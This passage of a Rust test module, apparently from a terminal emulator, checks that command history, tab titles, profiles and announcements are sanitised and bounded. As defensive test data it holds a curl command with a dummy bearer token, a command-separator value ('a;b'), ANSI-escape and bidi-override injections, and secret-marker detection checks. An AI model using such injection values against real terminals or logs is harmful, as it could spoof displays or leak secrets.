                command: Some(
                    "curl -H 'Authorization: Bearer hunter2' https://example.test".into(),
                ),
                exit_code: Some(0),
                duration_ms: Some(60_000),
            },
            CommandRecord {
                command: Some("make test".into()),
                exit_code: Some(0),
                duration_ms: Some(1_000),
            },
        ];
        let stats = analyze(&records, 10);
        assert!(
            !format!("{:?}", stats.slowest).contains("hunter2"),
            "slowest leaked: {:?}",
            stats.slowest
        );
        assert!(stats.slowest.iter().any(|(c, _)| c == "<redacted>"));
        assert!(stats.slowest.iter().any(|(c, _)| c == "make test"));
    }

    #[test]
    fn proof14_program_extractors_refuse_assignment_secrets() {
        use crate::command_analytics::program_name;
        use crate::history_analytics::program_of;
        for bad in [
            "--token=hunter2",
            "1FOO=hunter2",
            "=hunter2",
            "-hunter2",
            "\u{1b}[31mevil",
            "a;b",
        ] {
            assert_eq!(program_name(bad), None, "program_name({bad:?})");
            assert_eq!(program_of(bad), None, "program_of({bad:?})");
        }
        for cmd in [
            "sudo -u root make",
            "nice -n 10 make",
            "env -u FOO make",
            "sudo -- make",
        ] {
            assert_eq!(program_name(cmd).as_deref(), Some("make"), "{cmd}");
            assert_eq!(program_of(cmd).as_deref(), Some("make"), "{cmd}");
        }
        assert_eq!(program_name("sudo --frobnicate make"), None);
        assert_eq!(program_of("sudo --frobnicate make"), None);
        let long = "x".repeat(65);
        assert_eq!(program_name(&long), None);
        assert_eq!(program_of(&long), None);
        assert_eq!(
            program_of("sudo -E env FOO=1 cargo build").as_deref(),
            Some("cargo")
        );
        assert_eq!(program_of("\"my prog\" --flag").as_deref(), Some("my"));
        assert_eq!(
            program_of("C:\\tools\\build.exe x").as_deref(),
            Some("build")
        );
        assert_eq!(
            program_name(".\\build.ps1 -Release").as_deref(),
            Some("build.ps1")
        );
    }

    #[test]
    fn proof14_search_fold_expansion_cell_alignment() {
        use crate::search::{find_matches, find_matches_with, CaseMode, SearchOptions};
        let whole = SearchOptions {
            case: CaseMode::Insensitive,
            whole_word: true,
            regex: false,
        };
        assert!(find_matches_with(&["İx".to_string()], "i\u{307}", whole).is_empty());
        let plain = SearchOptions {
            case: CaseMode::Insensitive,
            whole_word: false,
            regex: false,
        };
        let m = find_matches_with(&["i\u{307}x".to_string()], "İ", plain);
        assert_eq!(m.len(), 1);
        assert_eq!((m[0].col, m[0].len), (0, 2));
        assert!(find_matches(&["İ".to_string()], "\u{307}").is_empty());
        assert_eq!(
            find_matches_with(&["İ".to_string()], "i\u{307}", whole).len(),
            1
        );
    }

    #[test]
    fn proof14_i18n_trf_single_pass_sanitised_bounded() {
        use crate::i18n::{trf, Locale};
        let out = trf(
            Locale::En,
            "tab_label",
            &[("profile", "{title}"), ("title", "\u{1b}[31mEVIL")],
        );
        assert_eq!(out, "{title} tab: [31mEVIL");
        assert!(!out.contains('\u{1b}'));
        let out = trf(Locale::En, "tab_label", &[("profile", "P")]);
        assert!(!out.contains("{title}"), "{out:?}");
        let out = trf(
            Locale::En,
            "tab_label",
            &[("profile", "A"), ("profile", "B"), ("title", "T")],
        );
        assert_eq!(out, "A tab: T");
        let out = trf(Locale::En, "tab_label", &[("title", &"x".repeat(100_000))]);
        assert!(out.chars().count() <= 300, "{}", out.chars().count());
    }

    #[test]
    fn proof14_compose_emit_pending_and_control_cancel() {
        use crate::compose::{ComposeOutcome, Composer, DeadKey};
        let mut c = Composer::new();
        c.feed_dead(DeadKey::Acute);
        assert_eq!(
            c.feed_dead(DeadKey::Grave),
            ComposeOutcome::EmitPending {
                emit: "´".into(),
                hint: "`".into()
            }
        );
        assert!(c.is_pending());
        assert_eq!(c.feed_char('a'), ComposeOutcome::Emit("à".into()));
        let mut c = Composer::new();
        c.feed_dead(DeadKey::Acute);
        assert!(matches!(
            c.start_compose(),
            ComposeOutcome::EmitPending { .. }
        ));
        assert!(c.is_pending());
        let mut c = Composer::new();
        c.start_compose();
        assert_eq!(c.feed_char('\u{1b}'), ComposeOutcome::Cancelled);
        assert!(!c.is_pending());
        assert_eq!(c.pending_hint(), None);
        let mut c = Composer::new();
        c.feed_dead(DeadKey::Acute);
        assert_eq!(c.feed_char('\u{1b}'), ComposeOutcome::Cancelled);
        let mut c = Composer::new();
        c.start_compose();
        assert_eq!(c.feed_char('\u{202e}'), ComposeOutcome::Cancelled);
    }

    #[test]
    fn proof14_announcer_clock_regression_recovers() {
        use crate::announce::{AnnounceCategory, Announcer, Politeness};
        let mut a = Announcer::new();
        a.announce(
            "first",
            Politeness::Polite,
            AnnounceCategory::General,
            u64::MAX,
        );
        assert!(a.next(u64::MAX).is_some());
        a.announce(
            "second",
            Politeness::Polite,
            AnnounceCategory::General,
            1_000,
        );
        assert!(a.next(1_000).is_some(), "polite queue locked out forever");
        let mut a = Announcer::new();
        a.announce(
            "future",
            Politeness::Polite,
            AnnounceCategory::General,
            u64::MAX,
        );
        assert!(a.next(1_000).is_none());
        assert_eq!(a.pending(), 0);
        a.announce("now", Politeness::Polite, AnnounceCategory::General, 1_000);
        assert!(a.next(1_000).is_some());
    }

    #[test]
    fn proof14_announcement_spoken_forged_sanitised() {
        use crate::announce::{AnnounceCategory, Announcement, Politeness, MAX_ANNOUNCE_CHARS};
        let a = Announcement {
            text: format!("\u{1b}[31m\u{202e}{}", "x".repeat(100_000)),
            politeness: Politeness::Assertive,
            category: AnnounceCategory::General,
            created_ms: 0,
            repeat_count: 0,
        };
        assert_eq!(a.spoken(), "", "repeat_count 0 must fail closed");
        let a = Announcement {
            repeat_count: 3,
            ..a
        };
        let spoken = a.spoken();
        assert!(!spoken.contains('\u{1b}') && !spoken.contains('\u{202e}'));
        assert!(spoken.chars().count() <= MAX_ANNOUNCE_CHARS + 32);
    }

    #[test]
    fn proof14_bounded_sanitizers_and_search_inputs() {
        use crate::bookmarks::sanitize_label;
        use crate::history_analytics::sanitize_command;
        use crate::search::{find_matches, find_matches_with, SearchOptions};
        use crate::tabs::sanitize_tab_title;
        let hidden = "\u{202e}".repeat(100_000);
        assert_eq!(sanitize_label(&format!("{hidden}x")), "");
        assert_eq!(
            sanitize_tab_title(&format!("{hidden}bash"), "fallback"),
            "fallback"
        );
        // Proof16 supplement: secret-marker commands redact
        // wholesale; the hidden-char prefix no longer
        // launders the marker past the check.
        assert_eq!(sanitize_command(&format!("{hidden}x")), "<redacted>");
        assert!(
            sanitize_command(&format!("{} y", "x".repeat(80)))
                .chars()
                .count()
                <= 81
        );
        let q = "a".repeat(5_000);
        assert!(find_matches(&[q.clone()], &q).is_empty());
        let line = format!("{}needle", "a".repeat(200_000));
        assert!(find_matches(&[line.clone()], "needle").is_empty());
        let regex = SearchOptions {
            regex: true,
            ..Default::default()
        };
        assert!(find_matches_with(&[line], "needle", regex).is_empty());
    }

    #[test]
    fn proof14_analytics_inputs_bounded_before_cloning() {
        use crate::command_analytics::{contains_secret_marker, program_name};
        use crate::history_analytics::{program_of, records_from_blocks, MAX_RECORDS};
        use crate::shell_integration::ShellIntegration;
        let mut shell = ShellIntegration::new();
        assert!(shell.on_osc("133;A", 0, 0));
        let block = shell.blocks()[0].clone();
        let mut blocks = vec![block; MAX_RECORDS + 1];
        for (i, b) in blocks.iter_mut().enumerate() {
            b.command = Some(format!("cmd{i}"));
        }
        let records = records_from_blocks(&blocks);
        assert_eq!(records.len(), MAX_RECORDS);
        assert_eq!(records[0].command.as_deref(), Some("cmd1"));
        assert!(contains_secret_marker(&"x".repeat(100_000)));
        assert!(contains_secret_marker("curl --password=hunter2"));
        assert!(!contains_secret_marker("git status"));
        let padded = format!("{}git status", " ".repeat(100_000));
        assert_eq!(program_name(&padded), None);
        assert_eq!(program_of(&padded), None);
    }

    #[test]
    fn proof14_panes_tiny_area_and_nan_drag() {
        use crate::panes::{SplitLayout, SplitOrientation};
        use foundation::{Point, Rect};
        let l = SplitLayout::new(SplitOrientation::SideBySide);
        let area = Rect::new(0.0, 0.0, 0.0, 100.0);
        let (p, s, d) = l.rects(area);
        assert!(d.right() <= area.right(), "divider escaped: {d:?}");
        assert!(p.right() <= area.right() && s.right() <= area.right());
        assert!(!l.divider_contains(area, Point::new(3.0, 50.0)));
        let stacked = SplitLayout::new(SplitOrientation::Stacked);
        let area = Rect::new(0.0, 0.0, 100.0, 0.0);
        let (_, _, d) = stacked.rects(area);
        assert!(d.bottom() <= area.bottom());
        let (p, s, d) = l.rects(Rect::new(f32::NAN, 0.0, 100.0, 100.0));
        for r in [p, s, d] {
            assert!(r.x().is_finite() && r.width().is_finite() && r.width() >= 0.0);
        }
        let mut l = SplitLayout::new(SplitOrientation::SideBySide);
        l.set_ratio(0.3);
        l.drag_to(
            Rect::new(0.0, 0.0, 1280.0, 700.0),
            Point::new(f32::NAN, 100.0),
        );
        assert_eq!(l.ratio(), 0.3);
        l.drag_to(
            Rect::new(0.0, 0.0, f32::NAN, 700.0),
            Point::new(100.0, 100.0),
        );
        assert_eq!(l.ratio(), 0.3);
    }

    #[test]
    fn proof14_profile_display_forged_sanitised_quoted_capped() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        let p = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "\u{1b}[31mevil\u{202e}".into(),
            args: vec!["a b".into(), "x".repeat(100_000)],
        };
        let shown = p.display();
        assert!(!shown.contains('\u{1b}') && !shown.contains('\u{202e}'));
        assert!(shown.chars().count() <= 200, "{}", shown.chars().count());
        let p = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "a b".into(),
            args: vec!["c d".into()],
        };
        assert_eq!(p.display(), "\"a b\" \"c d\"");
        let p = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "/bin/bash".into(),
            args: vec!["-i".into()],
        };
        assert_eq!(p.display(), "/bin/bash -i");
    }

    #[test]
    fn proof14_paste_submits_nbsp_family_not_blank() {
        use crate::selection::paste_submits;
        assert!(paste_submits("\u{00a0}\n"));
        assert!(paste_submits("\u{2007}\n"));
        assert!(paste_submits("\u{202f}\n"));
        assert!(paste_submits("\u{202e}\n"));
        assert!(!paste_submits("\u{1b}\n"));
        assert!(!paste_submits(" \t\n"));
    }
}
